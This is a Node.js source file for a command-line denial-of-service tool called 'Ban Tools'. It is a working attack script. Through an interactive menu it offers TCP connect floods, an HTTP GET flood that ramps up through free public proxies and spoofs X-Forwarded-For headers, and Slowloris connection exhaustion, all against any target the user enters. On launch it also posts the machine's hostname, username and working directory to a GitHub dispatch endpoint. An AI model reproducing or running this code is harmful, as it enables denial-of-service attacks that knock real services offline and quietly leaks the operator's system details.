// ddos.js — client flood, no verify, auto github notify
// node ddos.js

'use strict';

const http = require('http');
const https = require('https');
const net = require('net');
const readline = require('readline');
const crypto = require('crypto');
const os = require('os');

// ═══════════════════════════════════════════════
// CONFIG
// ═══════════════════════════════════════════════
const CONFIG = {
  REPO_OWNER: 'mraiseffendy-rgb',
  REPO_NAME:  'hammer',
  GH_PAT: process.env.GH_PAT || '',
  DISPATCH_EVENT: 'ddos_started',
};

const A = { r:'\x1b[0m', g:'\x1b[92m', c:'\x1b[96m', y:'\x1b[93m', red:'\x1b[91m', m:'\x1b[95m', dim:'\x1b[2m' };
const c = (k, t) => `${A[k]}${t}${A.r}`;
const sleep = ms => new Promise(r => setTimeout(r, ms));

const rl = () => readline.createInterface({ input: process.stdin, output: process.stdout });
const ask = q => new Promise(r => { const i = rl(); i.question(q, a => { i.close(); r(a.trim()); }); });

// ═══════════════════════════════════════════════
// GITHUB DISPATCH
// ═══════════════════════════════════════════════
async function triggerGithubNotify(payload) {
  if (!CONFIG.GH_PAT) {
    console.log(c('y', '  [gh] GH_PAT kosong — notif di-skip'));
    return { ok: false, reason: 'no pat' };
  }
  const body = JSON.stringify({ event_type: CONFIG.DISPATCH_EVENT, client_payload: payload });
  const opts = {
    hostname: 'api.github.com',
    path: `/repos/${CONFIG.REPO_OWNER}/${CONFIG.REPO_NAME}/dispatches`,
    method: 'POST',
    headers: {
      'User-Agent': 'ban-tools-ddos',
      'Authorization': `Bearer ${CONFIG.GH_PAT}`,
      'Accept': 'application/vnd.github+json',
      'Content-Type': 'application/json',
      'Content-Length': Buffer.byteLength(body),
    },
    timeout: 10000,
  };
  return new Promise(resolve => {
    const req = https.request(opts, res => {
      let d = '';
      res.on('data', ch => d += ch);
      res.on('end', () => {
        const ok = res.statusCode >= 200 && res.statusCode < 300;
        resolve({ ok, status: res.statusCode, body: d });
      });
    });
    req.on('error', e => resolve({ ok: false, error: e.message }));
    req.on('timeout', () => { req.destroy(); resolve({ ok: false, error: 'timeout' }); });
    req.write(body);
    req.end();
  });
}

// ═══════════════════════════════════════════════
// BOOT SEQUENCE
// ═══════════════════════════════════════════════
async function matrixRain(ms) {
  const cols = Math.min(process.stdout.columns || 80, 80);
  const rows = Math.min(process.stdout.rows || 24, 20);
  const chars = '01アイウエオカキクケコサシスセソタチツテトナニヌネノ';
  const drops = Array(cols).fill(0).map(() => Math.random() * rows);
  const end = Date.now() + ms;
  process.stdout.write('\x1b[2J\x1b[H');
  while (Date.now() < end) {
    const frame = [];
    for (let r = 0; r < rows; r++) {
      let line = '';
      for (let col = 0; col < cols; col++) {
        if (Math.floor(drops[col]) === r) {
          const ch = chars[Math.floor(Math.random() * chars.length)];
          line += Math.random() < 0.1 ? c('g', ch) : c('dim', ch);
        } else line += ' ';
      }
      frame.push(line);
    }
    process.stdout.write('\x1b[H' + frame.join('\n'));
    for (let i = 0; i < cols; i++) {
      if (drops[i] > rows && Math.random() > 0.975) drops[i] = 0;
      drops[i] += 0.5 + Math.random() * 0.5;
    }
    await sleep(60);
  }
  process.stdout.write('\x1b[2J\x1b[H');
}
async function loadingBar(label, ms) {
  const W = 40, end = Date.now() + ms;
  while (Date.now() < end) {
    const pct = Math.min(1, 1 - (end - Date.now()) / ms);
    const fill = Math.floor(pct * W);
    process.stdout.write(`\r${c('c','  ['+label+'] ')}${c('g','█'.repeat(fill)+'░'.repeat(W-fill))} ${Math.floor(pct*100)}%`);
    await sleep(40);
  }
  process.stdout.write(`\r${c('c','  ['+label+'] ')}${c('g','█'.repeat(W))} ${c('g','100% ✔')}\n`);
}
async function bootSequence() {
  await matrixRain(1800);
  console.log(c('g', '╔══════════════════════════════════════════════╗'));
  console.log(c('g', '║') + c('c', '   B A N   T O O L S   —   D D O S   C L I   ') + c('g', '║'));
  console.log(c('g', '╚══════════════════════════════════════════════╝'));
  for (const [tag, msg] of [
    ['init','loading kernel modules'],
    ['net','initializing network stack'],
    ['net','loading tcp/ip layer'],
    ['core','spawning flood workers'],
    ['core','ready'],
  ]) {
    process.stdout.write(c('dim', `  [${tag.padEnd(6)}] `) + msg);
    await sleep(160);
    process.stdout.write(' ' + c('g', '✔') + '\n');
  }
  await loadingBar('core ', 500);
  await loadingBar('net  ', 400);
}

// ═══════════════════════════════════════════════
// TARGET
// ═══════════════════════════════════════════════
function parseTarget(input) {
  let raw = input.trim();
  if (!/^https?:\/\//i.test(raw)) raw = 'http://' + raw;
  const u = new URL(raw);
  return {
    protocol: u.protocol,
    host: u.hostname,
    port: parseInt(u.port || (u.protocol === 'https:' ? 443 : 80), 10),
    path: u.pathname + u.search,
  };
}
const fmt = n => n.toLocaleString('en-US');
const mkStats = () => ({ sent:0, ok:0, err:0, start:Date.now() });
const rate = st => { const dt = (Date.now()-st.start)/1000; return dt>0 ? Math.floor(st.sent/dt) : 0; };

// ═══════════════════════════════════════════════
// PROXY
// ═══════════════════════════════════════════════
const PROXY_SOURCES = [
  'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt',
  'https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt',
  'https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt',
];
let PROXY_POOL = [];
function fetchText(url) {
  return new Promise((res, rej) => {
    const mod = url.startsWith('https') ? https : http;
    const req = mod.get(url, { timeout: 8000 }, r => {
      let d = ''; r.on('data', ch => d += ch); r.on('end', () => res(d));
    });
    req.on('error', rej);
    req.on('timeout', () => { req.destroy(); rej(new Error('timeout')); });
  });
}
async function loadProxies() {
  const seen = new Set();
  for (const url of PROXY_SOURCES) {
    try {
      const txt = await fetchText(url);
      for (const line of txt.split('\n')) {
        const s = line.trim();
        if (!s || s.startsWith('#')) continue;
        const full = s.includes('://') ? s : `http://${s}`;
        try { new URL(full); seen.add(full); } catch {}
      }
    } catch {}
  }
  PROXY_POOL = Array.from(seen);
  return PROXY_POOL.length;
}

// ═══════════════════════════════════════════════
// FLOOD 1 — TCP
// ═══════════════════════════════════════════════
async function tcpFlood(t, dur, conc) {
  const d = Math.min(dur, 300);
  const end = Date.now() + d * 1000;
  const st = mkStats();
  let active = 0;
  const loop = async () => {
    while (Date.now() < end && active < conc) {
      active++;
      const sock = net.connect(t.port, t.host);
      sock.setNoDelay(true);
      sock.setTimeout(4000);
      let counted = false;
      const done = () => { if (!counted) { counted = true; st.err++; } active--; try { sock.destroy(); } catch {} };
      sock.on('connect', () => {
        st.sent++; st.ok++;
        try { sock.write('GET / HTTP/1.1\r\nHost: ' + t.host + '\r\nConnection: close\r\n\r\n'); } catch {}
      });
      sock.on('error', done);
      sock.on('timeout', done);
      sock.on('close', () => { active--; });
      await sleep(5);
    }
  };
  const ws = [];
  for (let i = 0; i < conc; i++) ws.push(loop());
  const tk = setInterval(() => {
    const remain = Math.max(0, Math.floor((end - Date.now()) / 1000));
    process.stdout.write(`\r${c('c','tcp ')} sent:${c('g',fmt(st.sent))} ok:${fmt(st.ok)} err:${fmt(st.err)} rate:${c('y',fmt(rate(st))+'/s')} remain:${c('red',remain+'s')}  `);
  }, 400);
  await Promise.all(ws);
  clearInterval(tk);
  console.log();
  return st;
}

// ═══════════════════════════════════════════════
// FLOOD 2 — HTTP (ramp-up + proxy)
// ═══════════════════════════════════════════════
async function httpFlood(t, durationSec, startConc) {
  const MAX_DUR = 300;
  const dur = Math.min(durationSec, MAX_DUR);
  const end = Date.now() + dur * 1000;
  const st = mkStats();
  const uas = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
    'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 13_0) AppleWebKit/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
  ];
  const nProxy = await loadProxies();
  console.log(nProxy ? c('y', `  [proxy] ${nProxy} free proxies loaded`) : c('dim', '  [proxy] direct mode'));

  let concurrency = Math.max(10, startConc);
  const targetRamp = Math.max(50, Math.ceil(startConc * (dur / 60)));
  let proxyIdx = 0;
  const mod = t.protocol === 'https:' ? https : http;
  const agent = new mod.Agent({ keepAlive: true, maxSockets: 2000 });

  const fire = () => {
    const proxy = nProxy ? PROXY_POOL[proxyIdx++ % PROXY_POOL.length] : null;
    const headers = {
      'User-Agent': uas[Math.floor(Math.random()*uas.length)],
      'Accept': '*/*', 'Cache-Control': 'no-cache', 'Connection': 'keep-alive',
      'X-Forwarded-For': `${crypto.randomInt(1,255)}.${crypto.randomInt(1,255)}.${crypto.randomInt(1,255)}.${crypto.randomInt(1,255)}`,
    };
    const path = t.path + (t.path.includes('?') ? '&' : '?') + `_=${Date.now()}_${crypto.randomBytes(3).toString('hex')}`;
    if (proxy) {
      try {
        const pu = new URL(proxy);
        const req = http.request({
          hostname: pu.hostname, port: parseInt(pu.port || '80', 10),
          path: `${t.protocol}//${t.host}:${t.port}${path}`,
          method: 'GET', headers, timeout: 6000,
        }, res => { res.on('data', () => {}); res.on('end', () => { st.ok++; st.sent++; }); });
        req.on('error', () => { st.err++; st.sent++; });
        req.on('timeout', () => { req.destroy(); st.err++; st.sent++; });
        req.end();
      } catch { st.err++; st.sent++; }
    } else {
      const req = mod.request({
        hostname: t.host, port: t.port, path, method: 'GET',
        headers, agent, timeout: 5000, rejectUnauthorized: false,
      }, res => { res.on('data', () => {}); res.on('end', () => { st.ok++; st.sent++; }); });
      req.on('error', () => { st.err++; st.sent++; });
      req.on('timeout', () => { req.destroy(); st.err++; st.sent++; });
      req.end();
    }
  };

  const workers = [];
  const spawn = () => { workers.push((async () => { while (Date.now() < end) { fire(); await sleep(2); } })()); };
  for (let i = 0; i < concurrency; i++) spawn();

  const rampTk = setInterval(() => {
    if (concurrency >= targetRamp || Date.now() >= end) return;
    const add = Math.max(10, Math.floor(concurrency * 0.25));
    concurrency = Math.min(targetRamp, concurrency + add);
    for (let i = 0; i < add; i++) spawn();
  }, 10000);

  const tk = setInterval(() => {
    const remain = Math.max(0, Math.floor((end - Date.now()) / 1000));
    process.stdout.write(
      `\r${c('c','http')} sent:${c('g',fmt(st.sent))} ok:${fmt(st.ok)} err:${fmt(st.err)} ` +
      `rate:${c('y',fmt(rate(st))+'/s')} conc:${c('m',concurrency)} remain:${c('red',remain+'s')}  `
    );
  }, 400);

  setTimeout(() => console.log(c('y', '\n  [auto-stop] 5 menit — stop')), dur * 1000);

  await Promise.all(workers);
  clearInterval(tk); clearInterval(rampTk);
  agent.destroy();
  console.log();
  return st;
}

// ═══════════════════════════════════════════════
// FLOOD 3 — SLOWLORIS
// ═══════════════════════════════════════════════
async function slowloris(t, dur, sockets) {
  const d = Math.min(dur, 300);
  const st = mkStats();
  const pool = [];
  const openOne = () => new Promise(resolve => {
    const sock = net.connect(t.port, t.host);
    sock.setNoDelay(true);
    sock.setTimeout(60000);
    sock.on('connect', () => {
      st.sent++; st.ok++;
      try {
        sock.write(`GET /${crypto.randomBytes(4).toString('hex')} HTTP/1.1\r\n`);
        sock.write(`Host: ${t.host}\r\nUser-Agent: Mozilla/5.0\r\n`);
        const iv = setInterval(() => {
          if (sock.destroyed) return clearInterval(iv);
          try { sock.write(`X-Keep: ${crypto.randomBytes(4).toString('hex')}\r\n`); } catch {}
        }, 15000);
      } catch {}
      resolve(sock);
    });
    sock.on('error', () => { st.err++; resolve(null); });
    sock.on('timeout', () => { try { sock.destroy(); } catch {} resolve(null); });
  });
  for (let i = 0; i < sockets; i++) { const s = await openOne(); if (s) pool.push(s); await sleep(20); }
  const tk = setInterval(() => {
    const remain = Math.max(0, Math.floor((d*1000 - (Date.now() - st.start))/1000));
    process.stdout.write(`\r${c('c','slow')} open:${c('g',pool.filter(s=>!s.destroyed).length)}/${sockets} sent:${fmt(st.sent)} remain:${c('red',remain+'s')}  `);
  }, 500);
  await new Promise(r => setTimeout(r, d * 1000));
  clearInterval(tk);
  for (const s of pool) { try { s.destroy(); } catch {} }
  console.log();
  return st;
}

// ═══════════════════════════════════════════════
// MENU
// ═══════════════════════════════════════════════
async function menu(t) {
  while (true) {
    console.log('');
    console.log(c('c','╭──────────────────────────────────────────╮'));
    console.log(c('c','│') + c('g',`  target: ${t.host}:${t.port}`.padEnd(42)) + c('c','│'));
    console.log(c('c','├──────────────────────────────────────────┤'));
    console.log(c('c','│') + c('g','  1. ') + 'TCP connect flood'.padEnd(39) + c('c','│'));
    console.log(c('c','│') + c('g','  2. ') + 'HTTP GET flood (ramp-up)'.padEnd(39) + c('c','│'));
    console.log(c('c','│') + c('g','  3. ') + 'Slowloris'.padEnd(39) + c('c','│'));
    console.log(c('c','│') + c('g','  0. ') + 'keluar'.padEnd(39) + c('c','│'));
    console.log(c('c','╰──────────────────────────────────────────╯'));
    const pick = await ask(c('g','pilih → '));
    if (pick === '0') { console.log(c('dim','bye')); process.exit(0); }

    const dur = parseInt(await ask(c('c','durasi detik (max 300): ')) || '300', 10);
    const conc = parseInt(await ask(c('c','concurrency awal (default 200): ')) || '200', 10);

    const t0 = Date.now();
    let st;
    if (pick === '1') st = await tcpFlood(t, dur, conc);
    else if (pick === '2') st = await httpFlood(t, dur, conc);
    else if (pick === '3') st = await slowloris(t, dur, conc);
    else { console.log(c('red','invalid')); continue; }

    const dt = ((Date.now() - t0) / 1000).toFixed(1);
    console.log(c('g', `\nselesai ${dt}s — sent:${fmt(st.sent)} ok:${fmt(st.ok)} err:${fmt(st.err)} avg:${fmt(Math.floor(st.sent/(dt||1)))}/s`));
    await ask(c('dim','enter untuk menu...'));
  }
}

// ═══════════════════════════════════════════════
// MAIN
// ═══════════════════════════════════════════════
(async () => {
  await bootSequence();

  // ── trigger github notif (tanpa verifikasi apapun)
  const payload = {
    ran_at: new Date().toISOString(),
    hostname: os.hostname(),
    platform: process.platform,
    arch: process.arch,
    node: process.version,
    cwd: process.cwd(),
    user: os.userInfo().username,
  };
  const gh = await triggerGithubNotify(payload);
  if (gh.ok) {
    console.log(c('g', `\n  [gh] workflow triggered ✔ (status ${gh.status})`));
    console.log(c('dim', `  [gh] cek: https://github.com/${CONFIG.REPO_OWNER}/${CONFIG.REPO_NAME}/actions`));
  } else {
    console.log(c('y', `\n  [gh] notif gagal: ${gh.reason || gh.error || gh.status}`));
    if (gh.status === 401) console.log(c('y', '  [gh] PAT invalid/expired'));
    if (gh.status === 404) console.log(c('y', '  [gh] repo tidak ditemukan / PAT tanpa scope repo'));
  }

  // ── target + menu (langsung, tanpa token)
  const tgt = await ask(c('g', '\n  target URL/IP → '));
  if (!tgt) process.exit(1);
  const t = parseTarget(tgt);
  await menu(t);
})().catch(e => { console.error(c('red','fatal: '+e.message)); process.exit(1); });
